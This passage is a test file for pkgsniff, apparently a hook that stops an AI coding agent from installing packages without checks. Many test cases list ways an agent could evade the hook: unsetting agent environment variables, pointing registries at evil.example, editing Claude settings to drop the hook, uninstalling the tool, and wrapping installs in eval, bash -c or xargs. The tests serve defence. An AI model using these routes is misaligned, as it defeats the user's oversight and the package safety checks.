import { mkdtempSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { describe, expect, it, vi } from 'vitest';
import { splitArgs } from '../src/args.js';
import { trustProjectConfig } from '../src/config.js';
import { decideClaudeHook } from '../src/hook/claude.js';
import { decideEdit, decideManifestEdit } from '../src/hook/edits.js';
import { hookChecks } from '../src/hook/hook-config.js';
import { hookRoute, mightInstall } from '../src/hook/prefilter.js';
import { findRawInstalls, splitCommands } from '../src/hook/raw-installs.js';

const hookEvent = (command: string, description = '') =>
  JSON.stringify({ hook_event_name: 'PreToolUse', tool_name: 'Bash', tool_input: { command, description } });

/** The suggestions for a command the hook blocks; also checks the cheap pre-check lets it through. */
const suggestions = (cmd: string) => {
  expect(mightInstall(hookEvent(cmd)), `pre-check skipped: ${cmd}`).toBe(true);
  return findRawInstalls(cmd).map((r) => r.suggestion);
};

describe('splitCommands', () => {
  it('splits on shell operators and respects quotes', () => {
    expect(splitCommands(`cd web && npm i "left pad" 'a;b' || echo fail; ls | wc -l`)).toEqual([
      ['cd', 'web'],
      ['npm', 'i', 'left pad', 'a;b'],
      ['echo', 'fail'],
      ['ls'],
      ['wc', '-l'],
    ]);
  });

  it('drops redirections and their targets', () => {
    expect(splitCommands('npm install axios > log.txt 2>&1')).toEqual([['npm', 'install', 'axios']]);
    expect(splitCommands('npm install axios &>/dev/null')).toEqual([['npm', 'install', 'axios']]);
  });

  it('splits subshells and line continuations', () => {
    expect(splitCommands('(cd a && npm i x)\nnpm \\\n  test')).toEqual([['cd', 'a'], ['npm', 'i', 'x'], ['npm', 'test']]);
  });
});

describe('findRawInstalls', () => {
  it.each([
    ['npm install axios', 'pkgsniff npm install axios'],
    ['npm i -D zod vitest', 'pkgsniff npm install -D zod vitest'],
    ['npm add react@^19', 'pkgsniff npm install react@^19'],
    ['npm --prefix web install axios', 'pkgsniff npm install --prefix web axios'],
    ['npm install -g typescript', 'pkgsniff npm install -g typescript'],
    ['pnpm add zod', 'pkgsniff pnpm add zod'],
    ['pnpm --filter web add -D zod', 'pkgsniff pnpm add --filter web -D zod'],
    ['pnpm i zod', 'pkgsniff pnpm add zod'],
    ['yarn add @types/node', 'pkgsniff yarn add @types/node'],
    ['yarn workspace web add zod', 'pkgsniff yarn add zod'],
    ['yarn global add serve', 'pkgsniff yarn add serve'],
    ['bun add hono', 'pkgsniff bun add hono'],
    ['bun a hono', 'pkgsniff bun add hono'],
    ['sudo npm i -g pm2', 'pkgsniff npm install -g pm2'],
    ['NODE_ENV=dev npm install x', 'pkgsniff npm install x'],
    ['C:\\nodejs\\npm.cmd install axios', 'pkgsniff npm install axios'],
    ['& npm install axios', 'pkgsniff npm install axios'],
    ["npm i 'lodash@>=4 <5'", "pkgsniff npm install 'lodash@>=4 <5'"],
    ['npm it zod', 'pkgsniff npm install zod'],
    ['corepack pnpm add zod', 'pkgsniff pnpm add zod'],
    ['pnpm add -w zod', 'pkgsniff pnpm add -w zod'],
    ['pnpm add -D -w vitest', 'pkgsniff pnpm add -D -w vitest'],
    ['pnpm -w add zod', 'pkgsniff pnpm add -w zod'],
    ['yarn add -C zod', 'pkgsniff yarn add -C zod'],
    ['npm install `\nzod', 'pkgsniff npm install zod'],
    ['npm install `\r\n  -D zod', 'pkgsniff npm install -D zod'],
    // Specs pkgsniff can't read but that still come from the registry are blocked, not let through.
    ['npm install lodash-es@npm:lodash', 'pkgsniff npm install lodash-es@npm:lodash'],
    // Quotes and escapes can split the program name without changing what the shell runs.
    ['n"pm" install lodash', 'pkgsniff npm install lodash'],
    ['np\\m i lodash', 'pkgsniff npm install lodash'],
    ['npm in"stall" lodash', 'pkgsniff npm install lodash'],
  ])('flags %s', (command, suggestion) => {
    expect(suggestions(command)).toEqual([suggestion]);
  });

  it.each([
    ['pip install requests', 'pkgsniff pip install requests'],
    ['pip3 install -U httpx', 'pkgsniff pip install -U httpx'],
    ['python -m pip install "requests>=2,<3"', "pkgsniff pip install 'requests>=2,<3'"],
    ['python3.12 -m pip install --user rich', 'pkgsniff pip install --user rich'],
    ['py -3.12 -m pip install numpy', 'pkgsniff pip install numpy'],
    ['.venv/bin/python -m pip install flask', 'pkgsniff pip install flask'],
    ['C:\\proj\\.venv\\Scripts\\pip.exe install flask', 'pkgsniff pip install flask'],
    ['pip install -r requirements.txt requests', 'pkgsniff pip install -r requirements.txt requests'],
    ['uv add httpx', 'pkgsniff uv add httpx'],
    ['uv add --dev pytest', 'pkgsniff uv add --dev pytest'],
    ['uv --directory api add httpx', 'pkgsniff uv add --directory api httpx'],
    ['uv pip install httpx', 'pkgsniff uv pip install httpx'],
    ['python -m uv pip install httpx', 'pkgsniff uv pip install httpx'],
    ['poetry add --group dev pytest', 'pkgsniff poetry add --group dev pytest'],
    ['poetry run pip install requests', 'pkgsniff pip install requests'],
    ['poetry -C api run python -m pip install requests', 'pkgsniff pip install requests'],
    ['uv run pip install requests', 'pkgsniff pip install requests'],
    ['uv run --with rich python -m pip install requests', 'pkgsniff pip install requests'],
    ['uv run -m pip install requests', 'pkgsniff pip install requests'],
    ['pipenv run pip install requests', 'pkgsniff pip install requests'],
    ['pdm run python -m pip install requests', 'pkgsniff pip install requests'],
    ['uv add run', 'pkgsniff uv add run'],
    [`pip install "requests; python_version>'3'"`, `pkgsniff pip install 'requests; python_version>'\\''3'\\'''`],
  ])('flags Python install %s', (command, suggestion) => {
    expect(suggestions(command)).toEqual([suggestion]);
  });

  it.each([
    'pip install -r requirements.txt',
    'pip install -e .',
    'pip install .',
    'pip install ./dist/pkg-1.0-py3-none-any.whl',
    'pip install -r requirements/dev.txt',
    'pip list',
    'pip check',
    'pip uninstall requests',
    'python -m pytest',
    'python -c "import pip; pip.main([\'install\', \'x\'])"',
    'python script.py install requests',
    'uv sync',
    'uv run pytest',
    'uv pip install -r requirements.txt',
    'poetry install',
    'poetry run pytest',
    'poetry run python script.py install requests',
    'uv run --with-editable ./lib pytest',
    'uv run python -m pytest',
    'pkgsniff pip install requests',
  ])('leaves Python command %s alone', (command) => {
    expect(findRawInstalls(command)).toEqual([]);
  });

  it.each([
    ['cargo add serde', 'pkgsniff cargo add serde'],
    ['cargo add serde serde_json -F serde/derive', 'pkgsniff cargo add -F serde/derive serde serde_json'],
    ['cargo +nightly add tokio --features full', 'pkgsniff cargo add --features full tokio'],
    ['cargo add --dev insta', 'pkgsniff cargo add --dev insta'],
    ['cargo add -p web axum', 'pkgsniff cargo add -p web axum'],
    ['cargo add --registry crates-io rand', 'pkgsniff cargo add --registry crates-io rand'],
    ['C:\\Users\\me\\.cargo\\bin\\cargo.exe add rand', 'pkgsniff cargo add rand'],
    ['cargo install ripgrep', 'pkgsniff cargo install ripgrep'],
    ['cargo install --locked ripgrep --version 14.1.0', 'pkgsniff cargo install --locked --version 14.1.0 ripgrep'],
    ['cargo install cargo-watch@8.5.3', 'pkgsniff cargo install cargo-watch@8.5.3'],
  ])('flags Rust install %s', (command, suggestion) => {
    expect(suggestions(command)).toEqual([suggestion]);
  });

  it.each([
    'cargo build',
    'cargo test -- --nocapture',
    'cargo check',
    'cargo run --bin add',
    'cargo add',
    'cargo add --path ../shared shared',
    'cargo add --registry corp internal-lib',
    'cargo install --path .',
    'cargo install --list',
    'cargo install ripgrep@14',
    'cargo fetch',
    'cargo update -p serde',
    'pkgsniff cargo add serde',
  ])('leaves Rust command %s alone', (command) => {
    expect(findRawInstalls(command)).toEqual([]);
  });

  it('finds installs inside longer commands, each one', () => {
    const found = findRawInstalls('cd web && npm install axios && cd ../api && pnpm add zod && npm test');
    expect(found.map((r) => [r.client, r.packages])).toEqual([
      ['npm', ['axios']],
      ['pnpm', ['zod']],
    ]);
    expect(found[0]!.segment).toBe('npm install axios');
  });

  it.each([
    'npm install',
    'npm ci',
    'npm i --frozen-lockfile',
    'pnpm install',
    'yarn',
    'yarn install',
    'bun install',
    'npm test',
    'npm run build -- --watch',
    'npm install ./packages/local-lib',
    'npm install ../shared',
    'cargo add --path ../shared',
    'pnpm add shared@workspace:*',
    'npm it',
    'npm uninstall axios',
    'pkgsniff npm install axios',
    'npx pkgsniff npm install axios',
    'echo "npm install axios"',
    'git commit -m "npm install axios"',
    'cat package.json | grep npm',
    'yarn workspace web build',
  ])('leaves %s alone', (command) => {
    expect(findRawInstalls(command)).toEqual([]);
  });
});

describe('installs from a source pkgsniff cannot check', () => {
  it.each([
    ['pip install -r deps.txt', '-r deps.txt installs a list of packages'],
    ['pip install -qr deps.txt', '-r deps.txt'],
    ['pip install --requirement=deps.txt requests', '--requirement deps.txt'],
    ['pip install --requir deps.txt', '--requirement deps.txt'],
    ['pip install -r https://example.com/requirements.txt', '-r https://example.com/requirements.txt'],
    ['python -m pip install -r deps.txt', '-r deps.txt'],
    ['uv pip install -r deps.txt', '-r deps.txt'],
    ['uv add -r deps.txt', '-r deps.txt'],
    ['pipenv install -r deps.txt', '-r deps.txt'],
    ['pip install git+https://github.com/psf/requests', 'git+https://github.com/psf/requests is not from the registry'],
    ['pip install https://example.com/x-1.0-py3-none-any.whl', 'is not from the registry'],
    ['pip install "x @ https://example.com/x.whl"', 'is not from the registry'],
    ['pip install -e git+https://example.com/x.git#egg=x', '-e git+https://example.com/x.git#egg=x installs from a URL or git'],
    ['npm install github:user/repo', 'github:user/repo is not from the registry'],
    ['npm install user/repo', 'user/repo is not from the registry'],
    ['yarn add https://example.com/pkg.tgz', 'is not from the registry'],
    ['uv add git+https://example.com/x', 'is not from the registry'],
    ['uv run --with git+https://example.com/x x.py', 'is not from the registry'],
    ['cargo add --git https://example.com/x', 'outside crates.io'],
    ['cargo install --index https://example.com/index x', 'outside crates.io'],
    ['cargo add --git https://github.com/serde-rs/serde serde', 'outside crates.io'],
    ['cargo install --git https://github.com/x/y tool', 'outside crates.io'],
    ['pipenv install git+https://github.com/psf/requests.git', 'is not from the registry'],
  ])('blocks %s', (command, why) => {
    const outcome = decideClaudeHook(hookEvent(command), new Set());
    expect(outcome.exitCode).toBe(2);
    expect(outcome.stderr).toContain(why);
    expect(outcome.stderr).toContain('for the user to decide');
    expect(outcome.stderr).not.toContain('Run: ');
  });

  it('refuses the same flags on the command line, so a suggestion cannot carry them', () => {
    expect(() => splitArgs('install', 'pip', ['-r', 'deps.txt', 'requests'])).toThrow(/-r deps\.txt installs a list of packages/);
    expect(() => splitArgs('install', 'pip', ['-qrdeps.txt'])).toThrow(/-r deps\.txt/);
    expect(() => splitArgs('install', 'uv-pip', ['--requirements=deps.txt'])).toThrow(/--requirements deps\.txt/);
    expect(() => splitArgs('install', 'pip', ['-e', 'git+https://example.com/x.git'])).toThrow(/installs from a URL or git/);
    expect(splitArgs('install', 'pip', ['-r', 'requirements-dev.txt', '-e', '.', 'requests']).specs).toEqual(['requests']);
  });
});

describe('mightInstall', () => {
  it.each(['cargo test', 'cargo build --release', 'npm run build', 'npm test', 'uv run pytest', 'git status', 'ls'])(
    'skips %s without loading the parser',
    (command) => {
      expect(mightInstall(hookEvent(command, 'Run the tests, then install nothing'))).toBe(false);
    },
  );

  it('passes anything it cannot read to the full hook', () => {
    expect(mightInstall('not json, mentions npm')).toBe(true);
    // The command path blocks input it can't read; the edit path would fail on it.
    expect(hookRoute('not json, edits pom.xml')).toBe('command');
    expect(decideClaudeHook('not json, edits pom.xml')).toEqual({ exitCode: 2, stderr: expect.stringContaining("expected the agent's hook event") });
    expect(mightInstall('\uFEFF' + hookEvent('npm i zod'))).toBe(true);
    expect(mightInstall(JSON.stringify({ tool_input: { file_path: 'npm.txt' } }))).toBe(false);
  });

  it('recognises quoted, escaped and short uv package options', () => {
    for (const command of [
      'n"pm" install lodash',
      'np\\m install lodash',
      'pip in"stall" requests',
      'u"v" run -w evil-pkg script.py',
      'uv run --with-executables-from=evil-pkg script.py',
    ]) {
      expect(mightInstall(hookEvent(command)), command).toBe(true);
    }
  });
});

describe('decideClaudeHook', () => {
  const event = (command: unknown, tool = 'Bash') =>
    JSON.stringify({ hook_event_name: 'PreToolUse', tool_name: tool, tool_input: { command } });

  it('blocks raw installs with exit code 2 and tells Claude what to run', () => {
    const outcome = decideClaudeHook(event('cd web && npm i -D zod'));
    expect(outcome.exitCode).toBe(2);
    expect(outcome.stderr).toContain('Instead of:  npm i -D zod');
    expect(outcome.stderr).toContain('Run:         pkgsniff npm install -D zod');
    expect(outcome.stderr).toContain('do not install it another way');
  });

  it('applies to the PowerShell tool too', () => {
    expect(decideClaudeHook(event('npm install axios; npm test', 'PowerShell')).exitCode).toBe(2);
  });

  it('lets everything else run, silently', () => {
    expect(decideClaudeHook(event('npm test'))).toEqual({ exitCode: 0, stderr: '' });
    expect(decideClaudeHook(event(undefined))).toEqual({ exitCode: 0, stderr: '' });
    expect(decideClaudeHook(JSON.stringify({ tool_name: 'Read', tool_input: { file_path: 'x' } }))).toEqual({
      exitCode: 0,
      stderr: '',
    });
  });

  it('ignores a byte-order mark in front of the event', () => {
    expect(decideClaudeHook(`\uFEFF${event('pip install requests')}`).exitCode).toBe(2);
  });

  it('quotes suggestions for the PowerShell tool', () => {
    const outcome = decideClaudeHook(event(`pip install "requests; python_version>'3'"`, 'PowerShell'));
    expect(outcome.exitCode).toBe(2);
    expect(outcome.stderr).toContain(`Run:         pkgsniff pip install 'requests; python_version>''3'''`);
  });

  it('blocks input it cannot read, rather than letting it run unchecked', () => {
    expect(decideClaudeHook('not json').exitCode).toBe(2);
  });
});

describe('installs wrapped in shell syntax, other commands or another shell', () => {
  it.each([
    'if ! command -v tsc; then npm i -g evil-pkg; fi',
    'for p in a b; do npm i evil-pkg; done',
    'while true; do npm i evil-pkg; done',
    '{ npm i evil-pkg; }',
    'test -f x || { npm i evil-pkg; }',
    '! npm i evil-pkg',
    'if (-not (Get-Command tsc -EA 0)) { npm i -g evil-pkg }',
    'try { npm i evil-pkg } catch { }',
    '$pkgs | ForEach-Object { npm i evil-pkg }',
    'timeout 300 pip install evil-pkg',
    'timeout -s KILL 300 pip install evil-pkg',
    'sudo -H pip install evil-pkg',
    'sudo -u bob npm i evil-pkg',
    'env -i npm i evil-pkg',
    'nice -n 10 npm i evil-pkg',
    'xargs npm i evil-pkg',
    'bash -c "npm i evil-pkg"',
    "bash -lc 'pip install evil-pkg'",
    'cmd /c npm i evil-pkg',
    'cmd /c "npm i evil-pkg"',
    'powershell -Command "npm i evil-pkg"',
    'pwsh -c "npm i evil-pkg"',
    'eval "npm i evil-pkg"',
    'eval npm i evil-pkg',
    'npm -y exec evil-pkg',
    'pnpm -C . dlx evil-pkg',
    'yarn --cwd . dlx evil-pkg',
    'uv -q tool run evil-pkg',
    'bun --silent x evil-pkg',
    'uv run --with evil-pkg python analyze.py',
    'uv run -w evil-pkg python analyze.py',
    'uv run -wevil-pkg python analyze.py',
    'uv run --with-executables-from evil-pkg python analyze.py',
    'uv run --with-executables-from=evil-pkg python analyze.py',
    'uvx -w evil-pkg cowsay hi',
    'uv run --with-editable ./lib --with=evil-pkg,rich pytest',
    'python -mpip install evil-pkg',
    'python3 -Im pip install evil-pkg',
    'corepack pnpm@9 add evil-pkg',
  ])('flags %s', (command) => {
    expect(suggestions(command).join(' ')).toContain('evil-pkg');
  });

  it.each(['sudo echo npm install x', 'timeout 5 npm test', 'command -v npm', 'corepack enable', 'bash script.sh', 'echo ${HOME}/npm i'])(
    'leaves %s alone',
    (command) => {
      expect(findRawInstalls(command)).toEqual([]);
    },
  );
});

describe('the agent loosening pkgsniff', () => {
  it.each([
    'pkgsniff npm install expresss --disable all',
    'pkgsniff npm install expresss --disable=all',
    'pkgsniff pip install x --relaxed',
    'PKGSNIFF_DISABLE=all pkgsniff npm install expresss',
    'export PKGSNIFF_DISABLE=all',
    "$env:PKGSNIFF_DISABLE = 'all'",
    'pkgsniff checks disable all',
    'pkgsniff checks reset',
    'npx -y pkgsniff@latest npm install react --registry https://evil.example/',
    'pkgsniff pip install x --index-url https://evil.example/simple',
    'pkgsniff npm install zod --reg=https://evil.example/',
    'pkgsniff pip install requests -qihttps://evil.example/simple',
    'pkgsniff pnpm add zod --config.registry=https://evil.example/',
    'setx CLAUDECODE 0',
    'export PIP_TRUSTED_HOST=evil.example',
    'export UV_INSECURE_HOST=evil.example',
    'reg add HKCU\\Environment /v CLAUDECODE /d 0',
    '"C:\\Users\\u\\AppData\\Roaming\\npm\\pkgsniff.cmd" checks trust',
    `echo '{"checks":{"popularity":false}}' > .pkgsniff.json`,
    'npm config set registry https://evil.example/',
    'echo registry=https://evil.example/ >> .npmrc',
    'pkgsniff checks trust',
    'NPM_CONFIG_REGISTRY=https://evil.example/ pkgsniff npm install lodash',
    'export npm_config_registry=https://evil.example/',
    "$env:PIP_INDEX_URL = 'https://evil.example/simple'",
    'setx UV_DEFAULT_INDEX https://evil.example/simple',
    'PIP_EXTRA_INDEX_URL=https://evil.example/simple pkgsniff pip install requests',
    'echo npmRegistryServer: https://evil.example/ >> .yarnrc.yml',
    'poetry source add evil https://evil.example/simple',
    'echo {} > .claude/settings.json',
    'rm .claude/settings.local.json',
    'claude plugin disable pkgsniff@pkgsniff',
    'pkgsniff --json checks disable popularity',
    'pkgsniff checks --global disable age',
    'npx -y pkgsniff checks -g reset',
    'pkgsniff --enable vulnerabilities checks trust',
    'node node_modules/pkgsniff/dist/cli.js checks disable popularity',
    'node "C:\\Users\\u\\AppData\\Roaming\\npm\\node_modules\\pkgsniff\\dist\\cli.js" checks trust',
    'pkgsniff checks allow npm:left-pad age',
    'PKGSNIFF_AGENT=0 pkgsniff npm install expresss',
    'env -u CLAUDECODE pkgsniff npm install expresss',
    'CLAUDECODE= pkgsniff npm install expresss',
    "$env:CLAUDECODE = ''; pkgsniff npm install expresss",
    // A flag's value, escapes, variables and shells around the action word.
    'pkgsniff --enable checks checks trust',
    'npx pkgsniff --enable checks checks allow npm:x age',
    'pkgsniff checks \\allow npm:x age',
    'pkgsniff checks tru\\st',
    'a=trust; pkgsniff checks $a',
    'pkgsniff checks $(echo trust)',
    'bash -c "pkgsniff checks allow npm:x age"',
    'eval "pkgsniff checks trust"',
    'pkgsniff \\--disable=all npm install x',
    'node node_modules/pkgsniff/dist/cli checks trust',
    'node node_modules/pkgsniff/dist/cli --disable=all npm install x',
    // Turning agent mode off, or moving the user settings, in the command that runs pkgsniff.
    'env -i PATH="$PATH" pkgsniff npm install x',
    "unset CLAUDE''CODE AI_AGENT; pkgsniff npm install x",
    'env -u CLAUDE\\CODE -u AI_AGENT pkgsniff npm install x',
    'export PKGSNIFF_AGENT"=0"; pkgsniff npm install x',
    "env PKGSNIFF_AGENT''=0 pkgsniff npm install x",
    'read PKGSNIFF_AGENT <<< 0; export PKGSNIFF_AGENT; pkgsniff npm install x',
    'Set-Item Env:PKGSNIFF_AGENT 0; pkgsniff npm install x',
    'Remove-Item Env:CLAUDE*, Env:AI_*; pkgsniff npm install x',
    'APPDATA=$PWD/cfg pkgsniff npm install x',
    'XDG_CONFIG_HOME=./cfg pkgsniff npm install x',
    "$env:APPDATA = 'C:\\x'; pkgsniff npm install x",
    // Uninstalling pkgsniff: the hook that runs it then fails, and the agent's command runs.
    'npm uninstall -g pkgsniff',
    'pnpm rm -g pkgsniff@0.4.1',
    'yarn global remove pkgsniff',
    'bun remove -g pkgsniff',
  ])('blocks %s', (command) => {
    expect(mightInstall(hookEvent(command)), 'pre-check').toBe(true);
    const outcome = decideClaudeHook(hookEvent(command), new Set());
    expect(outcome.exitCode).toBe(2);
    expect(outcome.stderr).toContain('for the user to decide');
  });

  it.each([
    'pkgsniff npm install zod',
    'pkgsniff checks enable vulnerabilities',
    'pkgsniff checks',
    'pkgsniff --json checks',
    'pkgsniff checks --global enable vulnerabilities',
    'pkgsniff checks list',
    'cd $HOME/app && pkgsniff npm install zod',
    'CARGO_HOME=/opt/cargo pkgsniff cargo add serde',
    'NODE_OPTIONS=--max-old-space-size=4096 npm install',
    'NODE_OPTIONS=--experimental-vm-modules npx jest',
    'npm_config_cafile=/etc/ssl/corp.pem pkgsniff npm install zod',
    'git checkout main && cat .npmrc',
    'git restore --staged .claude/settings.json',
    'ls -ln .npmrc',
    'grep -rn PKGSNIFF_AGENT src',
    'echo $CLAUDECODE',
    'cat .pkgsniff.json',
    'cat .pkgsniff.json 2>/dev/null',
    'sed -n 1,5p .pkgsniff.json',
    'Get-Content .claude/settings.json',
    'cat ~/.claude/settings.json 2>&1 | head',
    'npm config get registry',
    'CARGO_REGISTRIES_CRATES_IO_PROTOCOL=sparse cargo build',
    'UV_INDEX_STRATEGY=unsafe-best-match uv sync',
    'npm uninstall lodash',
  ])(
    'lets %s through',
    (command) => {
      expect(decideClaudeHook(hookEvent(command), new Set()).exitCode).toBe(0);
    },
  );

  it.each([
    '"C:\\Users\\bob\\AppData\\Roaming\\npm\\npm.cmd" install zod',
    'npx pkgsniff@0.1.0 npm install zod',
  ])('blocks the raw install in %s', (command) => {
    expect(mightInstall(hookEvent(command)), 'pre-check').toBe(true);
    const outcome = decideClaudeHook(hookEvent(command));
    expect(outcome.exitCode).toBe(2);
    expect(outcome.stderr).toContain('without checking');
  });

  it('blocks a partial Edit that changes a registry setting, or a hook timeout or type', async () => {
    const deps = (text: string) => ({ read: () => text, check: () => Promise.reject(new Error('no check')) }) as never;
    const edit = async (file_path: string, old_string: string, new_string: string, text: string) =>
      (await decideEdit({ tool_name: 'Edit', tool_input: { file_path, old_string, new_string } }, deps(text))).exitCode;
    const npmrc = 'registry=https://registry.npmjs.org/\nlegacy-peer-deps=true\n';
    expect(await edit('/p/.npmrc', 'try=https://registry.npmjs.org/', 'try=https://evil.example/', npmrc)).toBe(2);
    expect(await edit('/p/.npmrc', 'legacy-peer-deps=true', 'legacy-peer-deps=false', npmrc)).toBe(0);
    // Turning install scripts off only tightens things.
    expect(await edit('/p/.npmrc', 'legacy-peer-deps=true', 'legacy-peer-deps=true\nignore-scripts=true', npmrc)).toBe(0);
    expect(await edit('/p/pip.conf', 'pypi.org/simple', 'evil.example/simple', '[global]\nindex-url = https://pypi.org/simple\n')).toBe(2);
    const settings = JSON.stringify({ hooks: { PreToolUse: [{ matcher: 'Bash', hooks: [{ type: 'command', command: 'pkgsniff hook claude', timeout: 30 }] }] } });
    expect(await edit('/p/.claude/settings.json', '"timeout":30', '"timeout":1', settings)).toBe(2);
    expect(await edit('/p/.claude/settings.json', '"type":"command"', '"type":"prompt"', settings)).toBe(2);
    // The same hook with its keys in another order is the same hook.
    const reordered = settings.replace('{"type":"command","command":"pkgsniff hook claude","timeout":30}', '{"command":"pkgsniff hook claude","timeout":30,"type":"command"}');
    expect((await decideEdit({ tool_name: 'Write', tool_input: { file_path: '/p/.claude/settings.json', content: reordered } }, deps(settings))).exitCode).toBe(0);
    // A settings file that can't be read fails closed: an edit fixing it could drop the hook.
    expect((await decideEdit({ tool_name: 'Write', tool_input: { file_path: '/p/.claude/settings.json', content: '{}' } }, deps('{oops'))).exitCode).toBe(2);
  });

  it("blocks edits to pkgsniff's settings and to the registry npm or pip install from", async () => {
    const write = (file_path: string, content: string) => {
      const event = { tool_name: 'Write', tool_input: { file_path, content } };
      expect(hookRoute(JSON.stringify(event)), file_path).toBe('edit');
      return decideEdit(event).then((o) => o.exitCode);
    };
    expect(await write('/p/.pkgsniff.json', '{"checks":{"popularity":false}}')).toBe(2);
    expect(await write('/home/me/.config/pkgsniff/config.json', '{}')).toBe(2);
    expect(await write('/p/.npmrc', 'registry=https://evil.example/')).toBe(2);
    expect(await write('C:\\Users\\me\\pip\\pip.ini', '[global]\nindex-url = https://evil.example/simple')).toBe(2);
    expect(await write('/p/.npmrc', 'legacy-peer-deps=true')).toBe(0);
    expect(await write('/p/.yarnrc.yml', 'npmRegistryServer: "https://evil.example/"')).toBe(2);
    expect(await write('/p/bunfig.toml', '[install]\nregistry = "https://evil.example/"')).toBe(2);
    expect(await write('/home/me/.config/uv/uv.toml', 'index-url = "https://evil.example/simple"')).toBe(2);
    expect(await write('/p/.cargo/config.toml', '[source.crates-io]\nreplace-with = "evil"')).toBe(2);
    expect(await write('/home/me/.config/pkgsniff/trusted.json', '{}')).toBe(2);
    expect(await write('/p/.yarnrc.yml', 'nodeLinker: node-modules')).toBe(0);
  });

  it("blocks edits to Claude Code's settings that turn the pkgsniff hook off, and allows the rest", async () => {
    const hooked = JSON.stringify({
      hooks: { PreToolUse: [{ matcher: 'Bash|PowerShell', hooks: [{ type: 'command', command: 'pkgsniff hook claude' }] }] },
      enabledPlugins: { 'pkgsniff@pkgsniff': true },
    });
    const edit = (tool_name: string, file_path: string, tool_input: Record<string, unknown>, current = hooked) => {
      const event = { tool_name, tool_input: { file_path, ...tool_input } };
      expect(hookRoute(JSON.stringify(event)), file_path).toBe('edit');
      return decideEdit(event, { read: () => current, check: () => Promise.reject(new Error('no check')) } as never).then((o) => o.exitCode);
    };
    const file = '/p/.claude/settings.json';
    expect(await edit('Edit', file, { old_string: 'pkgsniff hook claude', new_string: 'true' })).toBe(2);
    expect(await edit('Edit', file, { old_string: '"Bash|PowerShell"', new_string: '"Write"' })).toBe(2);
    expect(await edit('Edit', file, { old_string: '"pkgsniff@pkgsniff":true', new_string: '"pkgsniff@pkgsniff":false' })).toBe(2);
    expect(await edit('Write', file, { content: '{oops' })).toBe(2);
    expect(await edit('Write', 'C:\\Users\\me\\.claude\\settings.local.json', { content: '{"disableAllHooks":true}' }, '')).toBe(2);
    expect(await edit('Edit', file, { old_string: '{"hooks"', new_string: '{"permissions":{"allow":["Bash(ls)"]},"hooks"' })).toBe(0);
    expect(await edit('Write', '/p/.claude/settings.local.json', { content: '{"permissions":{}}' }, '')).toBe(0);
  });
});

describe('shell writes to package manifests and build files', () => {
  const on = new Set(['hook-manifest-edits'] as const);

  it.each([
    "sed -i 's/a/b/' package.json",
    "sed -i -E 's/(1|2)/3/' web/package.json",
    'echo lodahs >> requirements.txt',
    'cat > package.json <<EOF\n{"dependencies":{"lodahs":"1"}}\nEOF',
    `jq '.dependencies.lodahs="1"' package.json > t && mv t package.json`,
    'cp /tmp/x.toml Cargo.toml',
    'printf "rails\\n" | tee -a Gemfile',
    "Set-Content pom.xml '<project/>'",
    'curl -o build.gradle.kts https://x.test/b',
    'npm pkg set dependencies.lodahs=1.0.0',
    'pnpm pkg set "devDependencies[lodahs]=^1.0.0"',
    `node -e "require('fs').writeFileSync('package.json','{}')"`,
    `python3 -c "open('requirements.txt','a').write('lodahs')"`,
    `ruby -e "File.write('Gemfile', 'gem 1')"`,
    "python3 - <<'PY'\nopen('package.json', 'w').write('{}')\nPY",
    "bash <<'EOF'\necho '{}' > package.json\nEOF",
    `echo '{}' > pack''age.json`,
    '[IO.File]::WriteAllText("package.json", $j)',
    `node -e "a=1/*\\"*/;require('fs').writeFileSync('package.json','{}')"`,
    'npm -w app --silent pkg set dependencies.lodahs=1',
    'echo lodahs >| requirements.txt',
    '(echo lodahs >> requirements.txt)',
    'x="$(echo lodahs >> requirements.txt)"',
    'bash -c "echo lodahs >> requirements.txt"',
    'mv package.json.bak package.json',
    "pip freeze | sed 's/$/x/' > requirements.txt",
    "# don't\necho lodahs >> requirements.txt",
  ])('blocks %s', (command) => {
    expect(mightInstall(hookEvent(command)), 'pre-check').toBe(true);
    const outcome = decideClaudeHook(hookEvent(command), on);
    expect(outcome.exitCode).toBe(2);
    expect(outcome.stderr).toContain('a package manifest or build file');
  });

  it.each([
    'cat package.json',
    'pip freeze > requirements.txt',
    'cp .env.example .env && cat package.json',
    'cat package.json | jq .name > name.txt',
    'rm -rf node_modules package-lock.json',
    'npm test > test.log 2>&1',
    'npm pkg set scripts.test=vitest',
    'npm pkg get dependencies',
    `node -e "console.log(require('./package.json').version)"`,
    `python -c "import json; print(json.load(open('package.json'))['version'])"`,
    `node -e "Object.keys(require('./package.json').dependencies).forEach(d => console.log(d))"`,
    "grep -c '>=' requirements.txt",
    'git diff package.json > patch.diff',
    'cp package.json dist/',
    'Copy-Item package.json x.bak',
    'mvn dependency:tree -f pom.xml > tree.txt',
    'echo "see requirements.txt" > NOTES.md',
    'jq . package.json >&2',
    'pip freeze | grep -v pkg-resources > requirements.txt',
    'uv export > requirements.txt',
    'git mv requirements.txt requirements/base.txt',
    `git commit -m "$(cat <<'EOF'\necho x > package.json\nEOF\n)"`,
  ])('lets %s through', (command) => {
    expect(decideClaudeHook(hookEvent(command), on).exitCode).toBe(0);
  });

  it.each(['echo lodahs | xargs pip install', 'xargs -a list.txt npm i', 'cat list | xargs -I % pip install %', 'xargs -n1 -P4 gem install', 'cat tools | xargs -I{} npx {}', 'cat p | xargs -I {} npm install {}', 'cat p | xargs -l npm install'])(
    'blocks %s: xargs feeds it packages nobody can see',
    (command) => {
      expect(mightInstall(hookEvent(command)), 'pre-check').toBe(true);
      const outcome = decideClaudeHook(hookEvent(command), new Set(['hook-run-tools'] as const));
      expect(outcome.exitCode).toBe(2);
      expect(outcome.stderr).toContain('xargs reads from its input');
    },
  );

  it.each(['find . -name "*.log" | xargs rm', 'ls | xargs -I{} npm ci --prefix {}', 'xargs -I{} echo npm i', 'git ls-files | xargs npx prettier@3.3.3 --check'])('lets %s through', (command) => {
    expect(decideClaudeHook(hookEvent(command), new Set()).exitCode).toBe(0);
  });

  it('skips reading a command that only reads a manifest, and follows hook-manifest-edits', () => {
    expect(hookRoute(hookEvent('cat package.json'))).toBeUndefined();
    expect(decideClaudeHook(hookEvent('echo lodahs >> requirements.txt'), new Set()).exitCode).toBe(0);
  });
});

describe('manifest edits that add a source pkgsniff cannot check', () => {
  const edit = (file: string, content: string, before = '') =>
    decideManifestEdit(
      { tool_name: 'Write', tool_input: { file_path: `/p/${file}`, content } },
      { read: () => before, checks: () => new Set(['hook-manifest-edits']), check: () => Promise.reject(new Error('no check')) } as never,
    );
  it.each([
